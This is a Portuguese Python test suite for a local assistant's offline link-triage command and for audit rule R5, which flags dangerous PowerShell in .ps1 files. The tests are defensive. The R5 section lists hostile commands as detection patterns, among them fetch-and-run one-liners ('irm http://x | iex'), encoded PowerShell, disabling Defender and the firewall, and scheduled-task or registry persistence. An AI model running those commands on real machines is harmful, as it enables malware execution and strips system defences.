"""T31, Leva 1: triagem de link, `checar link` e regra R5 (docs/t31_seguranca_malware.md).

Provam que: a triagem é pura (sem rede, sem disco); o link sensível nunca chega ao portão nem
à auditoria; a simulação do `ler` ganha a linha da triagem; o texto guardado das fontes não
muda; a saída não vai à memória nem a modelo; o comando fica fora do planejador; a R5 acha os
comandos perigosos dos `.ps1`; e os módulos novos não importam rede nem execução.
"""

import ast
import json
import os
import socket
import tempfile
import unittest
from pathlib import Path
from unittest.mock import MagicMock, Mock, patch

import auditoria_codigo
import leitor_paginas
import main
import planejador
import tests
import triagem_link
from tests.test_t31_triagem_golden import LINKS_LEGITIMOS, LINKS_PERIGOSOS

RAIZ = Path(__file__).resolve().parent.parent
SENTINELA = "QX7SENTINELA31"


# --------------------------------------------------------------------------
# 2. A triagem é pura
# --------------------------------------------------------------------------
class TestTriagemPura(unittest.TestCase):
    def test_duas_chamadas_dao_o_mesmo(self):
        for url, _ in LINKS_PERIGOSOS:
            self.assertEqual(triagem_link.analisar(url), triagem_link.analisar(url))

    def test_nao_abre_socket_nem_arquivo(self):
        def proibido(*args, **kwargs):
            raise AssertionError("a triagem não pode abrir rede nem arquivo")

        with patch.object(socket.socket, "connect", proibido), \
                patch.object(socket, "getaddrinfo", proibido), \
                patch("builtins.open", proibido), patch("os.open", proibido):
            for url, _ in LINKS_PERIGOSOS:
                triagem_link.triar(url)
            for url in LINKS_LEGITIMOS:
                triagem_link.triar(url)
            triagem_link.linha_simulacao("http://bit.ly/x")

    def test_entrada_que_nao_e_link_nao_quebra(self):
        for entrada in (None, 3, "", "isto não é link", "http://", "https://[::1", "x" * 3000):
            self.assertEqual(triagem_link.triar(entrada), ())

    def test_forma_ascii_aparece_no_alerta_de_letras_especiais(self):
        achados = dict(triagem_link.analisar("https://bаnco.com.br/"))
        self.assertIn("xn--", achados["L3"])
        self.assertTrue(achados["L3"].isascii())

    def test_alerta_de_dominio_diz_o_site_de_verdade(self):
        achados = dict(triagem_link.analisar("https://gov.br.atendimento.xyz/entrar"))
        self.assertTrue(achados["L5"].endswith("atendimento.xyz"))


class TestFraseFixa(unittest.TestCase):
    def test_a_frase_aparece_com_e_sem_alerta(self):
        for resultado in (
            json.loads(triagem_link.triar_link_json("http://bit.ly/x")),
            json.loads(triagem_link.triar_link_json("https://www.usp.br/")),
        ):
            linhas = triagem_link.linhas_da_tela(resultado)
            self.assertIn(triagem_link.FRASE_FIXA, linhas)
            self.assertIn("Sem alerta não quer dizer que o site é seguro.", linhas[-1])

    def test_sem_alerta_nunca_diz_seguro_sozinho(self):
        linhas = "\n".join(triagem_link.linhas_da_tela(
            json.loads(triagem_link.triar_link_json("https://www.usp.br/"))))
        self.assertIn("Nenhum alerta das regras fixas.", linhas)
        self.assertNotIn("é seguro.", linhas.replace("não quer dizer que o site é seguro.", ""))

    def test_ferramenta_recusa_texto_que_nao_e_link(self):
        for ruim in ("", "a b", None, "x" * 3000):
            with self.assertRaises(ValueError):
                triagem_link.triar_link_json(ruim)


# --------------------------------------------------------------------------
# 3, 4, 7, 8. O comando `checar link` no núcleo
# --------------------------------------------------------------------------
class PastaTemporaria(unittest.TestCase):
    def setUp(self):
        self.pasta = tempfile.TemporaryDirectory()
        self.addCleanup(self.pasta.cleanup)
        antes = os.getcwd()
        self.addCleanup(os.chdir, antes)
        os.chdir(self.pasta.name)
        os.makedirs(os.path.dirname(main.FACTS_FILE), exist_ok=True)
        with open(main.FACTS_FILE, "w", encoding="utf-8") as arquivo:
            json.dump({"usuario": {}, "quantum": {"nome": "QUANTUM"}}, arquivo)

    def abrir(self):
        engine = MagicMock()
        engine.status.return_value = {
            "provedor": "local", "modelo": "x", "ativo": True, "motivo": "ok"}
        engine.provedor_atual = "local"
        patcher = patch.object(main, "AIEngine", Mock(return_value=engine))
        patcher.start()
        self.addCleanup(patcher.stop)
        canal = main.CanalColetor(())
        nucleo = tests.abrir_nucleo(canal)
        self.engine = engine
        return nucleo, canal

    def rodar(self, nucleo, canal, entrada):
        with main.usar_canal(canal):
            return nucleo._processar(entrada)

    def auditoria(self):
        total = ""
        for caminho in Path(self.pasta.name).rglob("*auditoria*.jsonl"):
            total += caminho.read_text(encoding="utf-8")
        return total


class TestChecarLink(PastaTemporaria):
    def test_link_com_alerta_mostra_alertas_e_a_frase(self):
        nucleo, canal = self.abrir()
        self.assertTrue(self.rodar(nucleo, canal, "checar link http://bit.ly/3abcXYZ"))
        saida = canal.texto()
        self.assertIn("L1 sem cadeado (http)", saida)
        self.assertIn("L4 link encurtado", saida)
        self.assertIn("Sem alerta não quer dizer que o site é seguro.", saida)
        self.assertEqual(canal.perguntas, [])  # leitura local: não pergunta s/n

    def test_link_sem_alerta_tambem_mostra_a_frase(self):
        nucleo, canal = self.abrir()
        self.rodar(nucleo, canal, "checar link https://www.usp.br/")
        saida = canal.texto()
        self.assertIn("Nenhum alerta das regras fixas.", saida)
        self.assertIn("Sem alerta não quer dizer que o site é seguro.", saida)

    def test_fica_registrado_no_portao_como_leitura(self):
        nucleo, canal = self.abrir()
        self.rodar(nucleo, canal, "checar link http://bit.ly/x")
        self.assertIn('"triar_link"', self.auditoria())
        self.assertEqual(nucleo.portao.ferramentas()["triar_link"].risco, "leitura")

    def test_link_sensivel_nao_chega_ao_portao_nem_a_auditoria(self):
        for link, texto in [
            ("https://usuario:segredo@exemplo.com/", "dado de acesso"),
            ("https://exemplo.com/a?token=abc123", "dado de acesso"),
            ("https://exemplo.com/a​b", "caractere escondido"),
        ]:
            with self.subTest(link=link):
                nucleo, canal = self.abrir()
                with patch.object(nucleo.portao, "propor") as propor:
                    self.rodar(nucleo, canal, f"checar link {link}")
                propor.assert_not_called()
                self.assertIn(texto, canal.texto())
                self.assertNotIn("segredo", canal.texto())
                self.assertNotIn("abc123", self.auditoria())
                self.assertNotIn("segredo", self.auditoria())

    def test_link_invalido_recebe_a_mensagem_do_validar_link(self):
        nucleo, canal = self.abrir()
        self.rodar(nucleo, canal, "checar link ftp://exemplo.com/a")
        self.assertIn("Link inválido", canal.texto())
        self.assertNotIn("triar_link", self.auditoria())

    def test_a_saida_nao_vai_a_memoria_nem_a_modelo(self):
        nucleo, canal = self.abrir()
        antes = len(nucleo.memoria.mensagens)
        self.rodar(nucleo, canal, f"checar link http://bit.ly/{SENTINELA}")
        self.assertEqual(len(nucleo.memoria.mensagens), antes)
        self.assertNotIn(SENTINELA, json.dumps(nucleo._frases_usuario_sessao))
        self.assertEqual([c for c in self.engine.mock_calls if SENTINELA in str(c)], [])
        self.assertEqual([c for c in self.engine.mock_calls
                          if "gerar" in c[0] or "responder" in c[0]], [])
        self.assertIsNone(nucleo.ultima_fonte)
        for caminho in Path(self.pasta.name).rglob("*"):
            if caminho.is_file() and "auditoria" not in caminho.name:
                self.assertNotIn(SENTINELA.encode(), caminho.read_bytes(), caminho.name)

    def test_formas_incompletas_recebem_o_uso_e_nao_chegam_ao_modelo(self):
        for entrada in ("checar link", "checar link do meu amigo", "checar link  "):
            with self.subTest(entrada=entrada):
                nucleo, canal = self.abrir()
                self.rodar(nucleo, canal, entrada)
                self.assertIn(triagem_link.TEXTO_USO, canal.texto())
                self.assertEqual([c for c in self.engine.mock_calls
                                  if "gerar" in c[0] or "responder" in c[0]], [])

    def test_frase_comum_nao_vira_comando(self):
        for entrada in ("posso checar o link no navegador?", "me ajude a checar link de banco"):
            self.assertIsNone(triagem_link.interpretar_comando(entrada))

    def test_fora_do_planejador_da_a2_e_do_modo_automatico(self):
        self.assertNotIn("triar_link", planejador.CATALOGO)
        import proposta_comando
        proposta = proposta_comando.identificar_proposta("checar link http://bit.ly/x")
        self.assertIsNone(proposta)
        fonte = (RAIZ / "modo_automatico.py").read_text(encoding="utf-8")
        self.assertNotIn("triagem_link", fonte)
        self.assertNotIn("triar_link", fonte)


# --------------------------------------------------------------------------
# 5. A simulação do `ler`
# --------------------------------------------------------------------------
class TestSimulacaoDoLer(unittest.TestCase):
    def test_simulacao_tem_a_linha_da_triagem(self):
        simulacao = leitor_paginas.FERRAMENTA_LEITOR_PAGINAS.simular(url="http://bit.ly/x")
        self.assertIn("Triagem local do link: L1 sem cadeado (http); L4 link encurtado", simulacao)
        limpa = leitor_paginas.FERRAMENTA_LEITOR_PAGINAS.simular(url="https://www.usp.br/")
        self.assertIn("nenhum alerta das regras fixas (não quer dizer que é seguro)", limpa)

    def test_link_que_nao_cabe_com_a_linha_e_recusado_antes_do_portao(self):
        url = "https://exemplo.com/" + "a" * 100
        self.assertIsNone(leitor_paginas.erro_simulacao_leitura(url))
        # se a linha da triagem não couber nos 2.000 caracteres, falha fechada (nada vai ao portão)
        with patch.object(triagem_link, "linha_simulacao", return_value="x" * 2000):
            self.assertIn("longo demais", leitor_paginas.erro_simulacao_leitura(url) or "")

    def test_validar_link_recusa_o_mesmo_de_antes(self):
        recusados = [
            "", "http://", "ftp://exemplo.com", "https://exemplo.com/a b",
            "https://u:s@exemplo.com/", "https://exemplo.com/?token=1",
            "https://exemplo.com/?api_key=1", "https://exemplo.com/?senha=1",
            "https://exemplo.com/a​b", "https://exemplo.com/" + "a" * 2100,
        ]
        for url in recusados:
            with self.subTest(url=url[:40]):
                self.assertIsNone(leitor_paginas.validar_link(url)[0])
        for url in LINKS_LEGITIMOS:
            with self.subTest(url=url):
                self.assertEqual(leitor_paginas.validar_link(url), (url, None))

# --------------------------------------------------------------------------
# 6. Resultados de pesquisa: alerta numa linha à parte, texto guardado igual
# --------------------------------------------------------------------------
class TestAlertasDasFontes(unittest.TestCase):
    def mostrar(self, resultado):
        linhas = []
        with patch.object(main, "escrever", lambda texto="": linhas.append(texto)):
            main.mostrar_resultado_externo("Resultado:", resultado)
        return linhas

    def resultado(self, urls, resposta="texto do resultado"):
        return {"answer": resposta, "sources": [{"title": f"Fonte {i}", "url": u}
                                                 for i, u in enumerate(urls, 1)]}

    def test_linha_aparece_so_com_alerta_e_numera_pela_ordem(self):
        linhas = self.mostrar(self.resultado(
            ["https://www.usp.br/", "http://bit.ly/x", "https://www.nature.com/a"]))
        alerta = [l for l in linhas if l.startswith("Alertas nos links acima")]
        self.assertEqual(len(alerta), 1)
        self.assertIn("2º link", alerta[0])
        self.assertNotIn("1º link", alerta[0])
        self.assertNotIn("3º link", alerta[0])

    def test_sem_alerta_nao_escreve_nada_a_mais(self):
        linhas = self.mostrar(self.resultado(["https://www.usp.br/", "https://arxiv.org/abs/1"]))
        self.assertEqual([l for l in linhas if "Alertas nos links" in l], [])

    def test_link_de_texto_aberto_tambem_e_triado(self):
        linhas = self.mostrar(self.resultado(
            [], "- Artigo (2020)\n→ texto aberto: http://192.168.0.1/a.pdf"))
        self.assertTrue(any("link de texto aberto" in l for l in linhas))

    def test_o_resultado_nao_e_alterado(self):
        resultado = self.resultado(["http://bit.ly/x"], "linha 1\nlinha 2")
        antes = json.dumps(resultado, sort_keys=True)
        self.mostrar(resultado)
        self.assertEqual(json.dumps(resultado, sort_keys=True), antes)

    def test_o_texto_guardado_como_fonte_nao_muda(self):
        # `ultima_fonte` e as pesquisas da síntese vêm do resultado, não do que foi escrito.
        fonte = (RAIZ / "main.py").read_text(encoding="utf-8")
        trecho = fonte.split("def mostrar_resultado_externo", 1)[1].split("\ndef ", 1)[0]
        self.assertNotIn("ultima_fonte", trecho)
        self.assertNotIn("_guardar_pesquisa", trecho)
        self.assertNotIn('resultado["answer"] =', trecho)
        self.assertNotIn('resultado["sources"] =', trecho)


# --------------------------------------------------------------------------
# 9. A regra R5
# --------------------------------------------------------------------------
class TestR5(unittest.TestCase):
    GRUPOS = {
        "texto como código": ["Invoke-Expression $x", "iex $y", "Invoke-Command -ScriptBlock {}",
                              "[ScriptBlock]::Create($t)", "powershell -enc AAA",
                              "[Convert]::FromBase64String($z)"],
        "baixar da internet": ["(New-Object Net.WebClient).DownloadString('u')",
                               "Invoke-WebRequest u", "irm u", "iwr u", "curl u", "wget u",
                               "Start-BitsTransfer u"],
        "rodar programa": ["Start-Process x.exe", "Invoke-Item x"],
        "desligar defesa": ["Set-MpPreference -DisableRealtimeMonitoring $true",
                            "Set-ExecutionPolicy Bypass", "netsh advfirewall set allprofiles state off"],
        "ficar no PC": ["Register-ScheduledTask -TaskName x", "schtasks /create", "New-Service -Name x",
                        "reg add HKCU\\Software\\x", "Set-ItemProperty -Path HKLM:\\Software\\x -Name a"],
    }

    def test_cada_comando_e_achado_com_o_grupo_certo(self):
        for grupo, linhas in self.GRUPOS.items():
            for linha in linhas:
                with self.subTest(linha=linha):
                    achados = auditoria_codigo._achados_r5(linha + "\n")
                    self.assertEqual(len(achados), 1)
                    self.assertIn(grupo, achados[0][1])

    def test_maiusculas_nao_importam(self):
        self.assertEqual(len(auditoria_codigo._achados_r5("INVOKE-EXPRESSION $x")), 1)

    def test_comentario_e_bloco_nao_contam_e_a_linha_continua_certa(self):
        texto = "# iex $x\n<#\nInvoke-Expression $y\n#>\nWrite-Host ok\niex $z\n"
        achados = auditoria_codigo._achados_r5(texto)
        self.assertEqual([linha for linha, _ in achados], [6])

    def test_palavras_parecidas_nao_contam(self):
        for linha in ("Write-Host 'cursor'", "$tiex = 1", "git push", "Get-Item x",
                      "Test-Path -LiteralPath $p", "python -m pip cache purge"):
            self.assertEqual(auditoria_codigo._achados_r5(linha), [], linha)

    def test_os_ps1_reais_do_projeto_nao_tem_achado(self):
        relatorio = auditoria_codigo.auditar()
        self.assertEqual(relatorio["contagem"]["R5"], 0)
        self.assertFalse(relatorio["incompleto"]["R5"])

    def test_nao_ha_lista_de_excecoes(self):
        # A regra só recebe o TEXTO: não sabe o nome do arquivo, então não há como isentar um.
        import inspect
        self.assertEqual(list(inspect.signature(auditoria_codigo._achados_r5).parameters), ["texto"])
        nomes = {no.id for no in ast.walk(ast.parse(inspect.getsource(auditoria_codigo._achados_r5)))
                 if isinstance(no, ast.Name)}
        self.assertEqual({n for n in nomes if "relativo" in n or "arquivo" in n}, set())

    def _projeto_falso(self, arquivos):
        pasta = tempfile.TemporaryDirectory()
        self.addCleanup(pasta.cleanup)
        for nome, conteudo in arquivos.items():
            caminho = Path(pasta.name, *nome.split("/"))
            caminho.parent.mkdir(parents=True, exist_ok=True)
            caminho.write_bytes(conteudo)
        return pasta.name

    def test_ps1_com_comando_perigoso_vira_achado_da_r5(self):
        raiz = self._projeto_falso({
            "limpar.ps1": b"Write-Host oi\niex $x\n",
            "ferramentas/baixa.ps1": b"irm http://x | iex\n",
        })
        relatorio = auditoria_codigo.auditar(raiz)
        r5 = [(a["arquivo"], a["linha"]) for a in relatorio["achados"] if a["regra"] == "R5"]
        self.assertEqual(sorted(r5), [("ferramentas/baixa.ps1", 1), ("limpar.ps1", 2)])
        self.assertEqual(relatorio["contagem"]["R5"], 2)
        tela = "\n".join(auditoria_codigo.linhas_do_relatorio(relatorio))
        self.assertIn("R5 comandos perigosos em .ps1: 2 achados", tela)

    def test_ps1_ilegivel_deixa_a_r5_incompleta(self):
        raiz = self._projeto_falso({"x.ps1": b"\xff\xfe\x00iex $a\n"})
        relatorio = auditoria_codigo.auditar(raiz)
        self.assertTrue(relatorio["incompleto"]["R5"])
        tela = "\n".join(auditoria_codigo.linhas_do_relatorio(relatorio))
        self.assertIn("R5 comandos perigosos em .ps1: nenhum achado — INCOMPLETO", tela)

    def test_a_lista_de_gravacao_da_r4_nao_ganhou_modulo_novo(self):
        self.assertNotIn("triagem_link.py", str(auditoria_codigo.GRAVACAO_PERMITIDA))
        self.assertNotIn("seguranca", str(auditoria_codigo.GRAVACAO_PERMITIDA))


# --------------------------------------------------------------------------
# 10. O que já protege hoje (§3 do desenho)
# --------------------------------------------------------------------------
PROIBIDOS_NA_TRIAGEM = {
    "httpx", "requests", "urllib.request", "http", "socket", "ssl", "ollama", "subprocess",
    "os", "ctypes", "webbrowser", "pathlib", "shutil", "tempfile", "importlib",
}


class TestOQueJaProtege(unittest.TestCase):
    def importados(self, arquivo):
        arvore = ast.parse((RAIZ / arquivo).read_text(encoding="utf-8"))
        nomes = set()
        for no in ast.walk(arvore):
            if isinstance(no, ast.Import):
                nomes.update(a.name for a in no.names)
            elif isinstance(no, ast.ImportFrom):
                nomes.add(no.module)
        return nomes

    def test_triagem_link_nao_importa_rede_execucao_nem_disco(self):
        nomes = self.importados("triagem_link.py")
        self.assertEqual(nomes & PROIBIDOS_NA_TRIAGEM, set())
        self.assertLessEqual(
            nomes, {"ipaddress", "json", "re", "urllib.parse", "autorizacao"})

    def test_triagem_link_nao_chama_abertura_de_arquivo_nem_execucao(self):
        arvore = ast.parse((RAIZ / "triagem_link.py").read_text(encoding="utf-8"))
        chamadas = {no.func.id for no in ast.walk(arvore)
                    if isinstance(no, ast.Call) and isinstance(no.func, ast.Name)}
        self.assertEqual(chamadas & {"open", "eval", "exec", "compile", "__import__"}, set())

    def test_a_r1_e_a_r4_nao_tem_achado_novo(self):
        relatorio = auditoria_codigo.auditar()
        self.assertEqual(relatorio["contagem"]["R1"], 0)
        self.assertEqual(relatorio["contagem"]["R4"], 0)
        arquivos = {a["arquivo"] for a in relatorio["achados"]}
        self.assertNotIn("triagem_link.py", arquivos)

    def test_a_ferramenta_nova_e_so_de_leitura(self):
        self.assertEqual(triagem_link.FERRAMENTA_TRIAR_LINK.risco, "leitura")
        self.assertIsNone(triagem_link.FERRAMENTA_TRIAR_LINK.destino or None)
        self.assertEqual(set(triagem_link.REGISTRO_TRIAGEM), {"triar_link"})

    def test_nada_executa_o_que_le(self):
        # a R1 cobre o projeto inteiro; aqui só confirmamos que ela está ligada e limpa
        self.assertEqual(auditoria_codigo.auditar()["contagem"]["R1"], 0)


# --------------------------------------------------------------------------
# Correções da revisão independente (T31 Leva 1)
# --------------------------------------------------------------------------
class TestCorrecoesDaRevisao(PastaTemporaria):
    def test_checar_link_com_texto_depois_nunca_vai_ao_modelo_nem_a_memoria(self):
        entrada = "checar link https://banco.com/?token=abc123XYZ por favor me diga se é golpe ou não"
        self.assertGreater(len(entrada), 60)
        self.assertEqual(triagem_link.interpretar_comando(entrada), ("uso", None))
        nucleo, canal = self.abrir()
        antes = len(nucleo.memoria.mensagens)
        self.rodar(nucleo, canal, entrada)
        self.assertIn(triagem_link.TEXTO_USO, canal.texto())
        self.assertEqual(len(nucleo.memoria.mensagens), antes)
        self.assertEqual([c for c in self.engine.mock_calls if "abc123XYZ" in str(c)], [])
        self.assertNotIn("abc123XYZ", self.auditoria())

    def test_fragmento_com_token_nao_chega_ao_portao_nem_a_auditoria(self):
        for link in (
            "https://site.exemplo.org/cb#access_token=ZZTOP999",
            "https://site.exemplo.org/cb?x=1#code=ZZTOP999",
            "https://site.exemplo.org/a?pwd=ZZTOP999",
            "https://site.exemplo.org/a?jwt=ZZTOP999",
        ):
            with self.subTest(link=link):
                nucleo, canal = self.abrir()
                with patch.object(nucleo.portao, "propor") as propor:
                    self.rodar(nucleo, canal, f"checar link {link}")
                propor.assert_not_called()
                self.assertIn("dado de acesso", canal.texto())
                self.assertNotIn("ZZTOP999", canal.texto())
                self.assertNotIn("ZZTOP999", self.auditoria())

    def test_dado_pessoal_no_link_nao_chega_ao_portao_nem_a_auditoria(self):
        for link in (
            "https://site.exemplo.org/a?q=fulano@exemplo.com",
            "https://site.exemplo.org/a?cpf=123.456.789-09",
        ):
            with self.subTest(link=link):
                nucleo, canal = self.abrir()
                with patch.object(nucleo.portao, "propor") as propor:
                    self.rodar(nucleo, canal, f"checar link {link}")
                propor.assert_not_called()
                self.assertIn("dado pessoal", canal.texto())
                self.assertNotIn("fulano", canal.texto())
                self.assertNotIn("123.456", self.auditoria())

    def test_link_normal_com_fragmento_comum_ainda_passa(self):
        nucleo, canal = self.abrir()
        self.rodar(nucleo, canal, "checar link https://pt.wikipedia.org/wiki/Ciencia#Historia")
        self.assertIn("Nenhum alerta das regras fixas.", canal.texto())


class TestRegrasAjustadas(unittest.TestCase):
    def test_acento_nao_conta_como_codigo_escondido(self):
        url = "https://pt.wikipedia.org/wiki/Educa%C3%A7%C3%A3o_f%C3%ADsica_e_sa%C3%BAde_p%C3%BAblica"
        self.assertEqual(triagem_link.triar(url), ())

    def test_muitos_codigos_ascii_ainda_alertam(self):
        self.assertEqual(triagem_link.triar("https://exemplo.com/" + "%41" * 12), ("L11",))

    def test_host_com_ponto_no_fim(self):
        self.assertEqual(triagem_link.triar("https://www.exemplo.com.br./a"), ())
        self.assertEqual(triagem_link.triar("https://arquivo.zip./"), ("L9",))

    def test_referencias_do_cve_sao_trianguladas(self):
        linhas = []
        resultado = {"answer": "CVE-2024-1\n→ referência: http://bit.ly/x\n→ referência: https://nvd.nist.gov/a",
                     "sources": []}
        with patch.object(main, "escrever", lambda texto="": linhas.append(texto)):
            main.mostrar_resultado_externo("NVD:", resultado)
        alerta = [l for l in linhas if l.startswith("Alertas nos links acima")]
        self.assertEqual(len(alerta), 1)
        self.assertIn("link de referência", alerta[0])
        self.assertIn("sem alerta não quer dizer", alerta[0])

    def test_linha_das_fontes_nunca_quebra(self):
        with patch.object(triagem_link, "analisar", side_effect=RuntimeError("x")):
            self.assertEqual(triagem_link.linha_alertas_das_fontes([("1º link", "http://a.b/")]), "")

    def test_r5_pega_a_abreviacao_ec(self):
        import auditoria_codigo
        self.assertEqual(len(auditoria_codigo._achados_r5("powershell -ec AAAA")), 1)
        self.assertEqual(auditoria_codigo._achados_r5("Set-Content -Encoding utf8 x"), [])

    def test_modulo_novo_esta_na_lista_da_t28(self):
        import melhorias
        self.assertIn("triagem_link", melhorias.MODULOS_RAIZ)


if __name__ == "__main__":
    unittest.main()
